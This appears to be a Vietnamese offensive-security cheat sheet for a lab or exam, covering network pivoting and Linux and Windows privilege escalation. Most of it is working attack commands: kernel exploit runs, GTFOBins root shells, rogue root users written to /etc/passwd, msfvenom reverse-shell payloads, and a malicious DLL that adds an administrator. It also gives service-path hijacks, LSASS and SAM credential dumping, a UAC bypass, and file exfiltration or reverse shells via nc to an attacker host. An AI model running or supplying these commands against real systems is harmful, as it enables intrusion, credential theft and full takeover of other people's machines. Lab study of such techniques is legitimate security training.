# Agent2 trên Internal (10.10.10.20)
./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &

# Trong Ligolo: session 2 -> ifconfig -> start
sudo ip route add 10.10.20.0/24 dev ligolo

# Test
nmap -Pn -n -p- --min-rate 2000 10.10.20.10
nxc smb 10.10.20.10 -u user -p pass
```

Nếu agent2 không gọi được `192.168.88.100`, chạy trên pivot1:

```bash
socat TCP-LISTEN:11601,fork TCP:192.168.88.100:11601 &
```

rồi agent2 gọi `10.10.10.20:11601` (IP pivot1).

## 9. Kiểm tra kết nối sau pivot

```bash
ip route
ping -c1 <TARGET>
nc -nv <TARGET> 445
curl -s http://<TARGET>/
nmap -Pn -n -sT -p 88,389,445,3389,5985,5986,464,636 <DC>
```

- DC thường mở: 53, 88, 135, 139, 389, 445, 464, 636, 3268, 3269, 3389, 5985, 5986, 9389.
- Windows workstation: 135, 139, 445, 3389, 5985, 5986, 5040, 49664+.
- Nếu chỉ mở 445/5985: WinRM/SMB.
- Nếu có 88/389/636: AD DC.

## 10. Lỗi thường gặp

| Lỗi | Cách xử lý |
|---|---|
| Ligolo session không hiện | Kiểm tra agent chạy đúng IP/port, firewall, `-ignore-cert` |
| Route có nhưng ping không được | Kiểm tra `ip route`, chọn đúng session, `start` |
| Reverse shell không về | Dùng `listener_add`/socat, đặt LHOST = IP pivot/tun |
| Proxychains không kết nối | Kiểm tra SOCKS port, `strict_chain`, `proxy_dns`, dùng `-q` |
| nmap qua proxychains lỗi | Dùng `-sT -Pn`, hoặc chuyển sang Ligolo |
| Kerberos lỗi time skew | Đồng bộ giờ: `sudo ntpdate <DC>` hoặc `rdate -n <DC>` |
| AD không resolve tên miền | Thêm `--dns-server <DC>` hoặc sửa `/etc/hosts` |
| Chisel SOCKS không mở | Dùng `R:socks` (reverse), kiểm tra `--reverse` |
| Pivot 2 không gọi được Kali | `socat` relay trên pivot 1 hoặc SSH chain |

## 11. Nếu "proxy 2 lớp" là web proxy (Burp + upstream)

Trường hợp đề dùng proxy web 2 lớp (ví dụ Burp -> proxy nội bộ -> target):

- Burp Suite: `Proxy` -> `Settings` -> `Network` -> `Connections` -> `Upstream proxy servers` -> thêm proxy lớp 1 (IP:port, auth nếu có). Sau đó thêm proxy lớp 2 nếu Burp hỗ trợ chain, hoặc dùng `proxychains4 burpsuite` để Burp đi qua SOCKS chain.
- `proxychains4` + Burp: cấu hình `/etc/proxychains4.conf` với 2 SOCKS, chạy `proxychains4 -q burpsuite`, đặt listener Burp `127.0.0.1:8080`; trình duyệt dùng Burp làm proxy.
- `curl` qua 2 lớp: `curl --proxy socks5h://127.0.0.1:1080 --proxy socks5h://127.0.0.1:1081 ...` (một số bản curl chỉ nhận 1 proxy; dùng proxychains thay thế).
- Kiểm tra IP đầu ra: `proxychains4 -q curl -s https://ifconfig.me` (nếu có Internet) hoặc `curl -s http://<INTERNAL_IP>`.
- Với HTTPS và NTLM/Kerberos: cần cấu hình proxy tin cậy, tránh lỗi chứng chỉ; dùng `-k` khi test.

## 12. Ghi nhớ nhanh

- Pivot lớp 1: từ DMZ vào internal.
- Pivot lớp 2: từ internal vào AD.
- Luôn kiểm tra `ip a`/`ipconfig` sau mỗi shell mới.
- Luôn có listener đúng phía cho reverse shell.
- Luôn lưu lại lệnh + output để viết báo cáo.


---
# FILE: 03_LINUX_PRIVESC.md
---

# 03. LINUX PRIVILEGE ESCALATION

> Đề: **kernel LPE bằng PoC, không cần restart máy**, Linux có `gcc`. Vì vậy ưu tiên:
> 1) Kiểm tra kernel + PoC mới (CopyFail, DirtyFrag, Fragnesia, DirtyClone, CVE-2024-1086).
> 2) Kiểm tra misconfig nhanh (sudo, SUID, cap, cron, NFS, docker/lxd).
> 3) Kiểm tra credential/config để pivot.

## 1. Enum nhanh (chạy ngay sau khi có shell)

```bash
id; whoami; hostname
uname -a; cat /proc/version; cat /etc/os-release
lscpu | head -20
sudo -l; sudo -V 2>/dev/null | head -3
pkexec --version 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/passwd; cat /etc/shadow 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
systemctl list-timers --all 2>/dev/null
ps aux
ss -tunap
ip a; ip route
cat /etc/hosts; cat /etc/resolv.conf
env; history; cat ~/.bash_history 2>/dev/null
ls -la /home /root /opt /tmp /var/backups /var/www /srv 2>/dev/null
find / -writable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev)' | head -100
```

Chạy linpeas (tool có sẵn):

```bash
# copy từ Kali
wget http://<KALI>:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh -a 2>/dev/null | tee /tmp/linpeas.txt
```

Hoặc dùng bản có tại `/home/kali/OnThi_2026/tools/linux/linpeas.sh`.

`pspy` (nếu có) để theo dõi cron:

```bash
./pspy64 -pf -i 1000
```

## 2. Kiểm tra kernel và chọn PoC

```bash
uname -r
cat /proc/version
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
sysctl kernel.unprivileged_userns_clone 2>/dev/null
unshare -Urn true && echo "userns OK"
ls -l /usr/bin/su /usr/bin/passwd /usr/bin/mount
```

### Bảng CVE kernel 2023-2026

| CVE / tên | Ảnh hưởng | Điều kiện | PoC / lệnh nhanh |
|---|---|---|---|
| **CVE-2026-31431 CopyFail** | Kernel 2017 -> patch 2026-04; mọi distro | AF_ALG; user thường | `python3 PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py` (local) hoặc `PoC/copy-fail-c/exploit` |
| **CVE-2026-43284 + CVE-2026-43500 DirtyFrag** | xfrm-ESP (2017->2026-05), RxRPC (2023->2026-05) | userns, kernel modules | `cd PoC/dirtyfrag; gcc -O0 -Wall -o exp exp.c -lutil; ./exp` (local) |
| **CVE-2026-46300 Fragnesia** | ESP-in-TCP/skb coalesce, 2026-05 | userns | `gcc -O2 -w fragnesia.c -o exp; ./exp; /usr/bin/su` |
| **CVE-2026-43503 DirtyClone** | DirtyFrag variant, 2026-05 | userns + netns | repo `0xBlackash/CVE-2026-43503` |
| **CVE-2026-46331 pedit COW** | net/sched act_pedit, 5.18-7.1-rc7 | userns/CAP_NET_ADMIN | `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` |
| **CVE-2026-46333 ptrace** | ptrace/pidfd_getfd, kernel <=6.15 | user thường | `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` |
| **CVE-2024-1086** | Kernel 5.14-6.6 (nf_tables UAF) | userns, nf_tables | `cd PoC/CVE-2024-1086; make; ./exploit` (local) |
| **CVE-2024-0582** | Kernel 6.4-6.7.1 (io_uring) | io_uring | repo `ysanatomic/io_uring_LPE-CVE-2024-0582` |
| **CVE-2025-32463** | sudo 1.9.14 - 1.9.17 (`-R/--chroot`) | sudo có trong hệ thống | PoC `sudo-chwoot.sh`; chạy `./sudo-chwoot.sh` |
| **CVE-2023-4911 Looney Tunables** | glibc 2.34-2.38 | | PoC glibc tunables |
| **CVE-2023-0386** | OverlayFS, kernel < 6.2 | userns | PoC overlayfs |
| **CVE-2023-32233** | nf_tables UAF, 5.1-6.3.1 | userns | PoC nf_tables |
| **CVE-2021-4034 PwnKit** | polkit pkexec <= 0.120 | pkexec SUID | `PwnKit` / `PwnKit32` |
| **CVE-2022-0847 DirtyPipe** | kernel 5.8-5.16.10 | | `exploit-1` |

### CopyFail (ưu tiên số 1 nếu kernel trong khoảng 2017-2026 chưa patch)

PoC 732 byte, không cần biên dịch, sửa page cache của `/usr/bin/su`:

```bash
# OFFLINE: dùng repo đã clone (bản này hardcode /usr/bin/su và tự gọi su)
python3 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py
# hoặc bản C static
/home/kali/OnThi_2026/PoC/copy-fail-c/exploit

# ONLINE (nếu có Internet): bản copy.fail/exp nhận target SUID ở argv[1]
# curl -fsSL https://copy.fail/exp -o /tmp/copyfail.py
# python3 /tmp/copyfail.py /usr/bin/su && su
```

Lưu ý:
- Có thể truyền SUID binary khác: `python3 /tmp/copyfail.py /usr/bin/passwd`.
- Không cần restart; file trên disk không đổi (chỉ page cache).
- Nếu `su` không lên root, kiểm tra `id`, thử `su -` hoặc chạy lại với `/usr/bin/mount`/`/usr/bin/passwd`.
- Repo: `https://github.com/theori-io/copy-fail-CVE-2026-31431`, `https://copy.fail/`.

### DirtyFrag

```bash
# OFFLINE: dùng repo local, upload sang target rồi compile
cd /home/kali/OnThi_2026/PoC/dirtyfrag
gcc -O0 -Wall -o exp exp.c -lutil
./exp
# -> root shell
# dọn page cache (sau khi đã root):
echo 3 > /proc/sys/vm/drop_caches
```

Nếu không có mạng: dùng repo đã clone tại `/home/kali/OnThi_2026/PoC/dirtyfrag` (copy sang target).

### Fragnesia

Repo: `https://github.com/v12-security/pocs/tree/main/fragnesia` hoặc `0xBlackash/CVE-2026-46300`.

```bash
gcc -O2 -w fragnesia.c -o exp
./exp
# sau khi PoC chạy xong, chạy /usr/bin/su từ ngoài namespace
/usr/bin/su
```

### DirtyClone (CVE-2026-43503)

Repo đã có: `/home/kali/OnThi_2026/PoC/CVE-2026-43503` (0xBlackash) và `https://github.com/0xBlackash/CVE-2026-43503`.

```bash
# kiểm tra userns
unshare -Urn true && echo OK
# build/run theo README của repo (thường có Makefile hoặc file .c)
```

Metasploit: `exploit/linux/local/dirtyclone_cve_2026_43503`.

### CVE-2024-1086

```bash
# OFFLINE: dùng repo local, upload sang target rồi make
cd /home/kali/OnThi_2026/PoC/CVE-2024-1086
make
./exploit
```

Điều kiện: kernel 5.14-6.6 (trừ bản đã patch), userns bật, nf_tables. Không dùng trên kernel 6.4+ có `CONFIG_INIT_ON_ALLOC_DEFAULT_ON`.

### CVE-2025-32463 (sudo chroot)

Kiểm tra `sudo -V` (1.9.14 -> 1.9.17). PoC:

```bash
# Tải PoC (sudo-chwoot.sh) hoặc dùng repo đã clone
chmod +x sudo-chwoot.sh
./sudo-chwoot.sh
# -> root shell
```

Nội dung chính: tạo thư mục `woot`, `etc/nsswitch.conf` trỏ tới thư viện độc hại, `gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 woot1337.c`, rồi `sudo -R woot woot`.

### PwnKit (fallback nếu pkexec SUID)

```bash
# Tải PwnKit / PwnKit32
chmod +x PwnKit
./PwnKit
# hoặc
./PwnKit32
```

## 3. Sudo misconfig / GTFOBins

```bash
sudo -l
```

Nếu có `NOPASSWD` với binary, tra GTFOBins: https://gtfobins.org/

| Binary | Lệnh leo quyền |
|---|---|
| tar | `sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| find | `sudo find . -exec /bin/sh \; -quit` |
| vim | `sudo vim -c ':!/bin/sh'` |
| nano | `sudo nano` -> `Ctrl+R`, `Ctrl+X` -> `reset; sh 1>&0 2>&0` |
| less/more | `sudo less /etc/passwd` -> `!/bin/sh` |
| man | `sudo man man` -> `!/bin/sh` |
| python3 | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
| perl | `sudo perl -e 'exec "/bin/sh";'` |
| ruby | `sudo ruby -e 'exec "/bin/sh"'` |
| node | `sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0,1,2]})'` |
| awk/gawk | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| env | `sudo env /bin/sh` |
| cp/mv | Ghi đè `/etc/passwd` hoặc `/etc/sudoers` bằng file đã sửa |
| tee | `echo 'pwn::0:0:root:/root:/bin/bash' \| sudo tee -a /etc/passwd` |
| openssl | `sudo openssl enc -in /tmp/passwd -out /etc/passwd` |
| systemctl | Tạo unit trong `/dev/shm`, `sudo systemctl link ...`, `sudo systemctl enable --now ...` |
| crontab | `sudo crontab -e` thêm `* * * * * chmod u+s /bin/bash` |
| make | Tạo Makefile `all:; /bin/sh` rồi `sudo make` |
| git | `sudo git -p help` -> `!/bin/sh` |
| jq | `sudo jq -Rr . /path/file` (đọc file), hoặc dùng để ghi file |
| docker | `sudo docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh` |
| lxc | `lxc image import ...`, `lxc init ...`, `lxc config device add ...`, `lxc start`, `lxc exec ... /bin/sh` |

### Tạo user root trong /etc/passwd

```bash
# Tạo hash
openssl passwd -1 -salt x P@ssw0rd
# hoặc openssl passwd -6 P@ssw0rd
# Thêm dòng:
echo 'pwn:$1$...:0:0:root:/root:/bin/bash' >> /etc/passwd
su pwn
```

Khi có `sudo cp/mv/tee/openssl`:

```bash
cp /etc/passwd /tmp/passwd
echo 'pwn:$1$...:0:0:root:/root:/bin/bash' >> /tmp/passwd
sudo cp /tmp/passwd /etc/passwd
su pwn
```

## 4. SUID / SGID / Capabilities

### SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

| SUID binary | Lệnh |
|---|---|
| bash | `bash -p` |
| sh/dash | `sh -p` |
| find | `find . -exec /bin/sh -p \; -quit` |
| vim | `vim -c ':!/bin/sh'` |
| tar | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| python3 | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| perl | `perl -e 'exec "/bin/sh";'` |
| awk | `awk 'BEGIN {system("/bin/sh")}'` |
| env | `env /bin/sh -p` |
| less | `less /etc/passwd` -> `!/bin/sh` |
| man | `man man` -> `!/bin/sh` |
| git | `git -p help` -> `!/bin/sh` |
| openssl | `openssl enc -in /tmp/passwd -out /etc/passwd` |
| nmap | `nmap --interactive` -> `!sh` (nmap cũ) |
| cp | Ghi đè `/etc/passwd` (nếu có quyền ghi file nguồn) |

### Capabilities

```bash
getcap -r / 2>/dev/null
```

| Capability | Binary | Lệnh |
|---|---|---|
| `cap_dac_read_search` | gawk | `gawk '1' /etc/sudoers` / `gawk '1' /root/proof.txt` |
| `cap_dac_override` | tar | `tar -czf /tmp/root.tar.gz /root` hoặc ghi đè `/etc/passwd` |
| `cap_setuid+eip` | python3 | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| `cap_chown` | python3 | `python3 -c 'import os; os.chown("/etc/passwd", 33, 33)'` rồi sửa passwd |
| `cap_setgid` | python3 | tương tự setgid(0) |
| `cap_net_raw` | python/tcpdump | ít dùng để root, dùng cho sniff |

## 5. Cron / Systemd / Script

```bash
cat /etc/crontab
ls -la /etc/cron.* /var/spool/cron/crontabs
systemctl list-timers --all
ps aux | grep -i cron
```

- Tìm script trong cron mà user có quyền ghi -> chèn reverse shell/add user.
- Wildcard injection (tar, rsync, 7z) nếu cron chạy `tar *` trong thư mục user ghi được.
- PATH hijack nếu cron gọi lệnh không dùng đường dẫn tuyệt đối.
- `run-parts` trong `/etc/cron.hourly` nếu ghi được.
- Systemd unit writable hoặc `systemctl link` nếu có quyền.

Ví dụ systemd (từ bài cũ):

```bash
echo '[Service]
Type=oneshot
ExecStart=/bin/bash -c "HASH=$(openssl passwd 2) & echo eee:$HASH:0:0:root:/root:/bin/bash >> /etc/passwd"
[Install]
WantedBy=multi-user.target' > /dev/shm/b.service
/usr/bin/systemctl link /dev/shm/b.service
/usr/bin/systemctl enable --now /dev/shm/b.service
```

## 6. NFS `no_root_squash`

```bash
showmount -e <TARGET>
mkdir -p /tmp/nfs
mount -t nfs <TARGET>:/share /tmp/nfs -o nolock
cp /bin/bash /tmp/nfs/bash
chmod +s /tmp/nfs/bash
# trên target:
/tmp/nfs/bash -p
```

Hoặc copy SUID binary từ target về, sửa, đưa lại.

## 7. Docker / LXD / Container

```bash
id
groups
ls -l /var/run/docker.sock
docker ps 2>/dev/null
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
```

LXD/LXC:

```bash
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sudo ./build-alpine
lxc image import ./alpine*.tar.gz --alias x
lxc init x x -c security.privileged=true
lxc config device add x x disk source=/ path=/mnt/ recursive=true
lxc start x
lxc exec x /bin/sh
```

## 8. Credential hunting (Linux)

```bash
# Config web/app
grep -RInE 'pass(word)?|pwd|secret|token|api[_-]?key' /var/www /opt /srv /etc /home 2>/dev/null | head -100
find / -name '.env' -o -name 'wp-config.php' -o -name 'config.php' -o -name '*.bak' 2>/dev/null
cat /var/www/html/wp-config.php /var/www/html/config.php 2>/dev/null

# Lịch sử, SSH
cat /home/*/.bash_history /root/.bash_history 2>/dev/null
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name 'authorized_keys' 2>/dev/null
cat /home/*/.ssh/id_rsa 2>/dev/null

# Keepass / backup / zip / PDF
find / -iname '*.kdbx' -o -iname '*.zip' -o -iname '*.pdf' 2>/dev/null
exiftool <file>.pdf
zip2john <file>.zip > zip.hash; john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
keepass2john <file>.kdbx > kp.hash; john kp.hash --wordlist=/usr/share/wordlists/rockyou.txt

# Biến môi trường, script
env
cat /etc/environment
find /opt /usr/local /home -type f -name '*.sh' 2>/dev/null | xargs grep -l -i pass 2>/dev/null
```

## 9. Flag search

```bash
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' -o -iname 'user.txt' -o -iname 'root.txt' \) 2>/dev/null
cat /home/*/local.txt /home/*/user.txt /root/proof.txt /root/root.txt /root/flag.txt 2>/dev/null
```

## 10. Upload / chuyển file

```bash
# Kali -> target
python3 -m http.server 8000
wget http://<KALI>:8000/exp.c -O /tmp/exp.c
curl -s http://<KALI>:8000/exp.c -o /tmp/exp.c

# target -> Kali (nếu có nc)
nc <KALI> 9001 < /tmp/file

# base64 (khi không có wget/curl)
base64 -w0 file | ... (copy paste)
```

Biên dịch trên target:

```bash
gcc -O0 -Wall -o exp exp.c -lutil
gcc -static -o exp exp.c
```

## 11. Thứ tự ưu tiên khi leo quyền

1. `sudo -l` (NOPASSWD + GTFOBins).
2. SUID/capabilities lạ.
3. Credentials trong config/history/backup.
4. Cron/systemd writable.
5. Kernel PoC mới (CopyFail/DirtyFrag/Fragnesia/DirtyClone).
6. Kernel PoC cũ (CVE-2024-1086, CVE-2023-4911, PwnKit).
7. NFS/docker/lxd/passwd writable.

## 12. Lưu ý

- Không reboot sau khi dùng page-cache exploit (CopyFail/DirtyFrag/DirtyClone/Fragnesia); nếu cần dọn, `echo 3 > /proc/sys/vm/drop_caches` khi đã root.
- Nếu PoC treo/crash, thử lại với SUID binary khác; ghi chú lại.
- Copy PoC từ `/home/kali/OnThi_2026/PoC/` sang target khi không có Internet.
- Luôn kiểm tra `unshare -Urn true` trước khi dùng PoC cần userns.
- Kiểm tra `sudo -V`, `pkexec --version`, `ldd --version` để chọn đúng CVE.


---
# FILE: 04_WINDOWS_PRIVESC.md
---

# 04. WINDOWS PRIVILEGE ESCALATION

> Đề nhấn mạnh: **DLL hijacking**, **dịch vụ**, **quyền cấp thừa**. Có 2 máy Windows, 1 là AD.
> Có dùng `x86_64-w64-mingw32-gcc` để build DLL/EXE.
> Không BOF -> tập trung logic bug, service misconfig, token privilege, CVE mới.

## 1. Enum nhanh sau khi có shell

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ver
ipconfig /all
route print
arp -a
netstat -ano
net user
net localgroup administrators
net group "Domain Admins" /domain
cmdkey /list
set
dir C:\Users
dir C:\Users\<user>\Desktop
```

PowerShell:

```powershell
powershell -ep bypass -nop
Set-ExecutionPolicy Bypass -Scope Process -Force
Get-ChildItem Env:
Get-ChildItem -Path C:\Users -Force
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Get-CimInstance Win32_Service | Select Name,DisplayName,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-LocalUser; Get-LocalGroupMember -Group Administrators
```

Tool nhanh:

```cmd
C:\Windows\Temp\winpeas.exe
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks"
Seatbelt.exe -group=all
```

## 2. Dịch vụ (service) - ưu tiên số 1

### 2.1 Liệt kê

```cmd
sc query type= service state= all
sc qc <SERVICE>
sc qc BackupService
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"' -and $_.PathName -match ' '} | Select Name,PathName,StartName,State
```

### 2.2 Unquoted Service Path

Điều kiện:
- `PathName` có dấu cách, không nằm trong dấu nháy.
- User có quyền ghi vào một thư mục cha trong chuỗi đường dẫn.
- Có quyền restart service (hoặc service tự restart/reboot).

Ví dụ: `C:\Program Files\Backup Service\backup.exe` -> thử đặt:
- `C:\Program Files\Backup.exe`
- `C:\Program Files\Backup Service\backup.exe` (file thật)

Kiểm tra quyền ghi:

```cmd
icacls "C:\Program Files"
icacls "C:\Program Files\Backup Service"
accesschk.exe -uwdq "C:\Program Files"
```

Payload:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o Backup.exe
# hoặc dùng mingw
x86_64-w64-mingw32-gcc -o Backup.exe Backup.c -lws2_32
```

Upload rồi restart:

```cmd
copy C:\Windows\Temp\Backup.exe "C:\Program Files\Backup.exe"
sc stop BackupService
sc start BackupService
```

Nếu không có quyền stop/start: chờ reboot (nhưng đề nói hạn chế restart máy), hoặc tìm service khác, hoặc dùng DLL hijacking.

### 2.3 Weak Service ACL

```cmd
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv <user> *
```

Nếu có `SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`:

```cmd
sc config <SERVICE> binPath= "C:\Windows\Temp\evil.exe"
sc stop <SERVICE>
sc start <SERVICE>
```

Hoặc đổi sang `cmd /c ...`:

```cmd
sc config <SERVICE> binPath= "cmd /c net localgroup administrators <user> /add"
sc stop <SERVICE>; sc start <SERVICE>
```

### 2.4 Weak Binary / Folder ACL

```cmd
icacls "C:\Path\service.exe"
icacls "C:\Path\"
```

Nếu user có `(M)` hoặc `(F)`:
- Thay binary service bằng payload.
- Restart service.

### 2.5 DLL hijacking (trọng tâm đề)

Nguyên lý: service/app chạy quyền cao nạp DLL từ thư mục user ghi được (hoặc thiếu DLL trong search order).

Thứ tự tìm DLL của Windows (rút gọn):
1. Thư mục chứa EXE
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. Current directory
6. `%PATH%`

Cách phát hiện:
- `Process Monitor` (procmon): filter `Result is NAME NOT FOUND`, `Path ends with .dll`, `Process Name is <service>.exe` -> thấy DLL thiếu.
- `winPEAS` / `Seatbelt` / `DLLHijackHunter` / `Crassus`.
- Kiểm tra thư mục service/app: `icacls`, `dir`, xem có DLL nào bị thiếu hoặc ghi được.
- Tìm service chạy quyền SYSTEM/Administrator, path nằm trong thư mục user ghi được.

Khi đã xác định DLL cần giả:
```bash
# DLL đơn giản (reverse shell hoặc add user)
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
# hoặc msfvenom
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
```

Mẫu `evil.c`:

```c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
        // hoặc: WinExec("cmd.exe /c powershell -nop -c \"...reverse shell...\"", 0);
    }
    return TRUE;
}
```

Nếu service gọi hàm export cụ thể, cần export đúng tên. Xem export của DLL gốc:

```bash
x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"
# hoặc trên Windows: dumpbin /exports original.dll
```

Dùng `.def`:

```def
LIBRARY evil
EXPORTS
    ServiceMain
    WTSQueryUserToken
```

Compile:

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
```

Hoặc khai báo trong C:

```c
__declspec(dllexport) int ServiceMain(int argc, char **argv) {
    WinExec("cmd.exe /c ...", 0);
    return 0;
}
```

Sau khi đặt DLL vào đúng thư mục:
- Restart service (`sc stop/start`, `Restart-Service`), hoặc
- Chờ service tự nạp lại, hoặc
- Trigger chức năng của app (mở app, gọi API...).

Lưu ý:
- Nếu DLL bị lỗi, service có thể crash; ưu tiên `DllMain` chạy nhanh, tránh block.
- Có thể dùng `msfvenom -f dll` và `multi/handler`.
- Với DLL cần export: dùng `dumpbin /exports` hoặc `objdump -p` trên Kali để xem export của DLL gốc.

### 2.6 CVE-2026-50343 Dark Elevator (DLL hijacking qua InstallService)

- Windows 11 25H2, `InstallService` chạy SYSTEM đọc `StaticPluginMap` từ registry mà user thường ghi được.
- PoC: `https://github.com/Rat5ak/CVE-2026-50343-InstallService-EoP` (repo đã có trong `PoC/`, dùng `exploit.ps1`), `https://github.com/califio/publications/tree/main/MADBugs/windows-CVE-2026-50343` (prebuilt `bin\isrun.exe shell`).
- Lệnh Rat5ak:

```powershell
powershell.exe -ExecutionPolicy Bypass -File .\exploit.ps1 -PayloadDll "C:\Users\Public\isp_exploit.dll"
```

- Kiểm tra registry: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\InstallService\State` (quyền ghi của user thường).

### 2.7 CVE-2026-81963 TrustedHive (CBS COM + DLL sideload)

- Windows 11 23H2-26H1 / Server 2025 chưa patch 2026-09.
- PoC: `https://github.com/dis0rder0x00/TrustedHive` (release prebuilt `TrustedHive_PoC.exe` / `PoC_Boring`), `BarwSirati/CVE-2026-81963-TrustedDpx`.
- Chạy với quyền user thường -> SYSTEM.

### 2.8 Scheduled Tasks

```cmd
schtasks /query /fo LIST /v
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
```

- Tìm task chạy SYSTEM/Admin và script/binary user ghi được.
- Sửa script -> chờ task chạy -> SYSTEM.
- Nếu task chạy file trong thư mục user ghi được: thay file.

## 3. Token privileges (quyền cấp thừa)

```cmd
whoami /priv
```

### 3.1 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege

Thường gặp ở IIS app pool, service account, SQL Server, MSSQL.

| Tool | Dùng khi | Lệnh |
|---|---|---|
| GodPotato | Win8-11, Server 2012-2022 | `GodPotato.exe -cmd "cmd /c whoami"` |
| PrintSpoofer | Win10/Server 2019+ | `PrintSpoofer.exe -i -c cmd` |
| JuicyPotato | Win7-10 cũ, Server 2016 | `JuicyPotato.exe -l 1337 -p cmd.exe -a "/c whoami" -t * -c {CLSID}` |
| SigmaPotato | Win10/11/Server | `SigmaPotato.exe --revshell <LHOST> <LPORT>` hoặc `--cmd` |
| RoguePotato | Khi cần outbound TCP | `RoguePotato.exe -r <LHOST> -e 1337 -l 1337 -c "{CLSID}"` |
| SweetPotato | Tổng hợp | `SweetPotato.exe -p cmd.exe -a "/c whoami"` |

Ví dụ reverse shell:

```cmd
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\nc64.exe <LHOST> 4444 -e cmd.exe"
PrintSpoofer.exe -i -c "powershell -nop -c ..."
```

Lưu ý CLSID cho JuicyPotato phụ thuộc OS; tham khảo `https://ohpe.it/juicy-potato/CLSID/`.

### 3.2 SeBackupPrivilege / SeRestorePrivilege

Đọc file không có quyền (SAM/SYSTEM/NTDS.dit):

```cmd
reg save HKLM\SAM C:\Windows\Temp\sam
reg save HKLM\SYSTEM C:\Windows\Temp\system
reg save HKLM\SECURITY C:\Windows\Temp\security
```

Tải về Kali:

```bash
impacket-secretsdump -sam sam -system system -security security LOCAL
```

Với DC (SeBackup):

```cmd
diskshadow /s script.txt
# script.txt:
# set context clientaccessible
# set context persistent
# begin backup
# add volume C: alias cdrive
# create
# expose %cdrive% E:
# end backup
```

Hoặc `robocopy /B C:\Windows\NTDS C:\Temp\NTDS /E`.

### 3.3 SeTakeOwnershipPrivilege

```cmd
takeown /f C:\Windows\System32\config\SAM
icacls C:\Windows\System32\config\SAM /grant <user>:F
```

Dùng để chiếm file/service/driver.

### 3.4 SeDebugPrivilege

Dump LSASS:

```cmd
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

Hoặc `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"`.

### 3.5 SeLoadDriverPrivilege

BYOVD (Bring Your Own Vulnerable Driver) — ít gặp trong đề cơ bản; dùng PoC nếu có.

## 4. AlwaysInstallElevated

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Nếu cả hai = 1:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

## 5. UAC bypass (khi đã là local admin nhưng medium integrity)

- Kiểm tra: `whoami /groups | findstr /i "High Mandatory"` / `whoami /priv`.
- Công cụ: `UACME` (akagi), fodhelper, computerdefaults, sdclt.
- Lệnh mẫu fodhelper (registry):

```cmd
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe /c ..." /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
```

## 6. Kernel LPE Windows 2024-2026

Kiểm tra build:

```cmd
wmic os get buildnumber
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

| CVE / tên | Ảnh hưởng | PoC / ghi chú |
|---|---|---|
